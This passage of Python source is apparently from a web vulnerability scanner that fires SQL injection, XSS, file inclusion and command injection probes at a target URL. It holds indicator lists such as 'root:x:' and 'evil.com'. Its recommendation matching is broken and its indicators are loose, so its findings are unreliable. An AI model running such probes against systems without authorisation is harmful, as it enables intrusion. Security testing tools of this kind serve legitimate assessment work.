            elif 'drupal' in content.lower():
                technologies['cms'] = 'Drupal'
            
            # JavaScript frameworks
            if 'jquery' in content.lower():
                technologies['js_framework'] = 'jQuery'
            if 'react' in content.lower():
                technologies['js_framework'] = 'React'
            if 'angular' in content.lower():
                technologies['js_framework'] = 'Angular'
            if 'vue' in content.lower():
                technologies['js_framework'] = 'Vue.js'
            
            # Database detection
            if 'mysql' in content.lower():
                technologies['database'] = 'MySQL'
            elif 'postgresql' in content.lower():
                technologies['database'] = 'PostgreSQL'
            elif 'sqlite' in content.lower():
                technologies['database'] = 'SQLite'
            
            self.results['technologies'] = technologies
            
            if self.verbose:
                for tech, value in technologies.items():
                    print(f"{Fore.GREEN}[+] {tech}: {value}{Style.RESET_ALL}")
            
            return technologies
            
        except Exception as e:
            print(f"{Fore.RED}[!] Error detecting technologies: {str(e)}{Style.RESET_ALL}")
            return {}
    
    def test_sql_injection(self, url, parameter):
        """Test for SQL injection vulnerabilities"""
        print(f"{Fore.YELLOW}[*] Testing SQL injection on {parameter}{Style.RESET_ALL}")
        
        vulnerabilities = []
        
        # Test boolean-based SQL injection
        for payload in self.sql_payloads['boolean']:
            try:
                test_url = self.build_test_url(url, parameter, payload)
                response = self.session.get(test_url, timeout=self.timeout)
                
                # Check for SQL error messages
                sql_errors = [
                    'sql syntax', 'mysql_fetch', 'oracle error', 'postgresql error',
                    'sql server error', 'sqlite error', 'database error'
                ]
                
                for error in sql_errors:
                    if error.lower() in response.text.lower():
                        vulnerabilities.append({
                            'type': 'SQL Injection (Boolean-based)',
                            'parameter': parameter,
                            'payload': payload,
                            'evidence': f"SQL error detected: {error}",
                            'severity': 'High'
                        })
                        break
                
                # Check for different response lengths (potential boolean injection)
                if len(response.content) > 0:
                    # Store baseline response for comparison
                    baseline_response = self.session.get(url, timeout=self.timeout)
                    if abs(len(response.content) - len(baseline_response.content)) > 100:
                        vulnerabilities.append({
                            'type': 'SQL Injection (Boolean-based)',
                            'parameter': parameter,
                            'payload': payload,
                            'evidence': 'Significant response length difference',
                            'severity': 'Medium'
                        })
                
            except Exception as e:
                if self.verbose:
                    print(f"{Fore.RED}[!] Error testing SQL injection: {str(e)}{Style.RESET_ALL}")
        
        # Test time-based SQL injection
        for payload in self.sql_payloads['time_based']:
            try:
                test_url = self.build_test_url(url, parameter, payload)
                start_time = time.time()
                response = self.session.get(test_url, timeout=15)
                response_time = time.time() - start_time
                
                if response_time > 5:  # If response takes more than 5 seconds
                    vulnerabilities.append({
                        'type': 'SQL Injection (Time-based)',
                        'parameter': parameter,
                        'payload': payload,
                        'evidence': f"Delayed response: {response_time:.2f}s",
                        'severity': 'High'
                    })
                
            except Exception as e:
                if self.verbose:
                    print(f"{Fore.RED}[!] Error testing time-based SQL injection: {str(e)}{Style.RESET_ALL}")
        
        return vulnerabilities
    
    def test_xss(self, url, parameter):
        """Test for XSS vulnerabilities"""
        print(f"{Fore.YELLOW}[*] Testing XSS on {parameter}{Style.RESET_ALL}")
        
        vulnerabilities = []
        
        for payload in self.xss_payloads:
            try:
                test_url = self.build_test_url(url, parameter, payload)
                response = self.session.get(test_url, timeout=self.timeout)
                
                # Check if payload is reflected in response
                if payload in response.text:
                    vulnerabilities.append({
                        'type': 'Cross-Site Scripting (XSS)',
                        'parameter': parameter,
                        'payload': payload,
                        'evidence': 'Payload reflected in response',
                        'severity': 'High'
                    })
                
                # Check for encoded payload reflection
                encoded_payload = urllib.parse.quote(payload)
                if encoded_payload in response.text:
                    vulnerabilities.append({
                        'type': 'Cross-Site Scripting (XSS)',
                        'parameter': parameter,
                        'payload': payload,
                        'evidence': 'Encoded payload reflected in response',
                        'severity': 'Medium'
                    })
                
            except Exception as e:
                if self.verbose:
                    print(f"{Fore.RED}[!] Error testing XSS: {str(e)}{Style.RESET_ALL}")
        
        return vulnerabilities
    
    def test_lfi_rfi(self, url, parameter):
        """Test for Local/Remote File Inclusion vulnerabilities"""
        print(f"{Fore.YELLOW}[*] Testing LFI/RFI on {parameter}{Style.RESET_ALL}")
        
        vulnerabilities = []
        
        # Test LFI
        for payload in self.lfi_payloads:
            try:
                test_url = self.build_test_url(url, parameter, payload)
                response = self.session.get(test_url, timeout=self.timeout)
                
                # Check for common file inclusion indicators
                lfi_indicators = [
                    'root:x:', 'windows', 'system32', 'drivers', 'etc',
                    'proc', 'version', 'cmdline', 'environ'
                ]
                
                for indicator in lfi_indicators:
                    if indicator.lower() in response.text.lower():
                        vulnerabilities.append({
                            'type': 'Local File Inclusion (LFI)',
                            'parameter': parameter,
                            'payload': payload,
                            'evidence': f"File inclusion indicator: {indicator}",
                            'severity': 'High'
                        })
                        break
                
            except Exception as e:
                if self.verbose:
                    print(f"{Fore.RED}[!] Error testing LFI: {str(e)}{Style.RESET_ALL}")
        
        # Test RFI
        for payload in self.rfi_payloads:
            try:
                test_url = self.build_test_url(url, parameter, payload)
                response = self.session.get(test_url, timeout=self.timeout)
                
                # Check for remote file inclusion indicators
                rfi_indicators = [
                    'evil.com', 'attacker.com', 'backdoor', 'shell'
                ]
                
                for indicator in rfi_indicators:
                    if indicator.lower() in response.text.lower():
                        vulnerabilities.append({
                            'type': 'Remote File Inclusion (RFI)',
                            'parameter': parameter,
                            'payload': payload,
                            'evidence': f"Remote file inclusion indicator: {indicator}",
                            'severity': 'Critical'
                        })
                        break
                
            except Exception as e:
                if self.verbose:
                    print(f"{Fore.RED}[!] Error testing RFI: {str(e)}{Style.RESET_ALL}")
        
        return vulnerabilities
    
    def test_command_injection(self, url, parameter):
        """Test for command injection vulnerabilities"""
        print(f"{Fore.YELLOW}[*] Testing command injection on {parameter}{Style.RESET_ALL}")
        
        vulnerabilities = []
        
        for payload in self.command_injection_payloads:
            try:
                test_url = self.build_test_url(url, parameter, payload)
                response = self.session.get(test_url, timeout=self.timeout)
                
                # Check for command injection indicators
                cmd_indicators = [
                    'root:', 'uid=', 'gid=', 'groups=', 'windows', 'system32',
                    'drivers', 'etc', 'hosts', 'net user', 'dir', 'ls -la'
                ]
                
                for indicator in cmd_indicators:
                    if indicator.lower() in response.text.lower():
                        vulnerabilities.append({
                            'type': 'Command Injection',
                            'parameter': parameter,
                            'payload': payload,
                            'evidence': f"Command injection indicator: {indicator}",
                            'severity': 'Critical'
                        })
                        break
                
            except Exception as e:
                if self.verbose:
                    print(f"{Fore.RED}[!] Error testing command injection: {str(e)}{Style.RESET_ALL}")
        
        return vulnerabilities
    
    def test_csrf(self, url):
        """Test for CSRF vulnerabilities"""
        print(f"{Fore.YELLOW}[*] Testing CSRF on {url}{Style.RESET_ALL}")
        
        vulnerabilities = []
        
        # Check if CSRF protection is missing
        try:
            response = self.session.get(url, timeout=self.timeout)
            
            # Look for forms without CSRF tokens
            forms = re.findall(r'<form[^>]*>', response.text, re.IGNORECASE)
            
            for form in forms:
                if 'csrf' not in form.lower() and 'token' not in form.lower():
                    vulnerabilities.append({
                        'type': 'Cross-Site Request Forgery (CSRF)',
                        'url': url,
                        'evidence': 'Form found without CSRF protection',
                        'severity': 'Medium'
                    })
                    break
            
        except Exception as e:
            if self.verbose:
                print(f"{Fore.RED}[!] Error testing CSRF: {str(e)}{Style.RESET_ALL}")
        
        return vulnerabilities
    
    def build_test_url(self, url, parameter, payload):
        """Build test URL with payload"""
        parsed = urlparse(url)
        params = parse_qs(parsed.query)
        
        # Add or update parameter with payload
        params[parameter] = [payload]
        
        # Rebuild URL
        new_query = urlencode(params, doseq=True)
        return f"{parsed.scheme}://{parsed.netloc}{parsed.path}?{new_query}"
    
    def scan_endpoint(self, endpoint):
        """Scan a single endpoint for vulnerabilities"""
        url = endpoint['url']
        parameters = endpoint['parameters']
        
        all_vulnerabilities = []
        
        # Test each parameter
        for param in parameters:
            # SQL Injection
            sql_vulns = self.test_sql_injection(url, param)
            all_vulnerabilities.extend(sql_vulns)
            
            # XSS
            xss_vulns = self.test_xss(url, param)
            all_vulnerabilities.extend(xss_vulns)
            
            # LFI/RFI
            lfi_vulns = self.test_lfi_rfi(url, param)
            all_vulnerabilities.extend(lfi_vulns)
            
            # Command Injection
            cmd_vulns = self.test_command_injection(url, param)
            all_vulnerabilities.extend(cmd_vulns)
        
        # CSRF testing
        csrf_vulns = self.test_csrf(url)
        all_vulnerabilities.extend(csrf_vulns)
        
        return all_vulnerabilities
    
    def run_scan(self):
        """Run comprehensive web vulnerability scan"""
        print(f"{Fore.CYAN}[*] Starting advanced web vulnerability scan...{Style.RESET_ALL}")
        start_time = time.time()
        
        # Discover endpoints
        endpoints = self.discover_endpoints()
        
        # Detect technologies
        technologies = self.detect_technologies()
        
        # Scan each endpoint
        all_vulnerabilities = []
        
        with ThreadPoolExecutor(max_workers=self.threads) as executor:
            future_to_endpoint = {executor.submit(self.scan_endpoint, endpoint): endpoint for endpoint in endpoints}
            
            for future in as_completed(future_to_endpoint):
                endpoint = future_to_endpoint[future]
                try:
                    vulnerabilities = future.result()
                    all_vulnerabilities.extend(vulnerabilities)
                    
                    if vulnerabilities:
                        print(f"{Fore.RED}[!] Found {len(vulnerabilities)} vulnerabilities in {endpoint['url']}{Style.RESET_ALL}")
                    
                except Exception as e:
                    print(f"{Fore.RED}[!] Error scanning {endpoint['url']}: {str(e)}{Style.RESET_ALL}")
        
        # Store results
        self.results['vulnerabilities'] = all_vulnerabilities
        self.results['scan_time'] = time.time() - start_time
        
        return self.results
    
    def generate_report(self, output_file=None):
        """Generate comprehensive vulnerability report"""
        print(f"\n{Fore.MAGENTA}[+] Generating vulnerability report...{Style.RESET_ALL}")
        
        # Calculate statistics
        total_vulns = len(self.results['vulnerabilities'])
        critical_vulns = len([v for v in self.results['vulnerabilities'] if v['severity'] == 'Critical'])
        high_vulns = len([v for v in self.results['vulnerabilities'] if v['severity'] == 'High'])
        medium_vulns = len([v for v in self.results['vulnerabilities'] if v['severity'] == 'Medium'])
        
        # Print summary
        print(f"\n{Fore.CYAN}=== VULNERABILITY SCAN SUMMARY ==={Style.RESET_ALL}")
        print(f"Target: {self.results['target']}")
        print(f"Scan time: {self.results['scan_time']:.2f} seconds")
        print(f"Endpoints discovered: {len(self.results['endpoints'])}")
        print(f"Total vulnerabilities: {total_vulns}")
        print(f"Critical: {critical_vulns}, High: {high_vulns}, Medium: {medium_vulns}")
        
        # Print detailed results
        if self.results['vulnerabilities']:
            print(f"\n{Fore.RED}=== VULNERABILITIES FOUND ==={Style.RESET_ALL}")
            
            for vuln in self.results['vulnerabilities']:
                severity_color = {
                    'Critical': Fore.RED,
                    'High': Fore.YELLOW,
                    'Medium': Fore.BLUE,
                    'Low': Fore.GREEN
                }.get(vuln['severity'], Fore.WHITE)
                
                print(f"\n{severity_color}[{vuln['severity']}] {vuln['type']}{Style.RESET_ALL}")
                print(f"  Evidence: {vuln['evidence']}")
                if 'parameter' in vuln:
                    print(f"  Parameter: {vuln['parameter']}")
                if 'payload' in vuln:
                    print(f"  Payload: {vuln['payload']}")
        
        # Generate recommendations
        self.results['recommendations'] = self.generate_recommendations()
        
        # Save report
        if output_file:
            with open(output_file, 'w') as f:
                json.dump(self.results, f, indent=2)
            print(f"\n{Fore.GREEN}[+] Report saved to: {output_file}{Style.RESET_ALL}")
        
        return self.results
    
    def generate_recommendations(self):
        """Generate security recommendations based on findings"""
        recommendations = []
        
        vuln_types = [v['type'] for v in self.results['vulnerabilities']]
        
        if 'SQL Injection' in vuln_types:
            recommendations.append("Implement parameterized queries and input validation")
            recommendations.append("Use ORM frameworks to prevent SQL injection")
        
        if 'Cross-Site Scripting (XSS)' in vuln_types:
            recommendations.append("Implement proper input validation and output encoding")
            recommendations.append("Use Content Security Policy (CSP) headers")
        
        if 'Local File Inclusion (LFI)' in vuln_types or 'Remote File Inclusion (RFI)' in vuln_types:
            recommendations.append("Implement strict file path validation")
            recommendations.append("Use allowlist for allowed file types")
        
        if 'Command Injection' in vuln_types:
            recommendations.append("Avoid using system() and exec() functions")
            recommendations.append("Implement proper input validation and sanitization")
        
        if 'Cross-Site Request Forgery (CSRF)' in vuln_types:
            recommendations.append("Implement CSRF tokens in all forms")
            recommendations.append("Use SameSite cookie attributes")
        
        return recommendations

def main():
    """Main function for command-line usage"""
    parser = argparse.ArgumentParser(
        description="Advanced Web Vulnerability Scanner - OWASP Top 10 testing",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="""
Examples:
  python3 advanced_web_scanner.py -u https://example.com
  python3 advanced_web_scanner.py -u https://example.com --threads 20 --verbose
  python3 advanced_web_scanner.py -u https://example.com --output report.json
        """
    )
    
    parser.add_argument('-u', '--url', required=True, help='Target URL')
    parser.add_argument('--threads', type=int, default=10, help='Number of threads (default: 10)')
    parser.add_argument('--timeout', type=int, default=10, help='Request timeout (default: 10)')
    parser.add_argument('--verbose', '-v', action='store_true', help='Verbose output')
    parser.add_argument('-o', '--output', help='Output file for JSON report')
    
    args = parser.parse_args()
    
    # Initialize scanner
    scanner = AdvancedWebScanner(
        target_url=args.url,
        threads=args.threads,
        timeout=args.timeout,
        verbose=args.verbose
    )
    
    # Run scan
    results = scanner.run_scan()
    
    # Generate report
    scanner.generate_report(args.output)

if __name__ == "__main__":
    main()
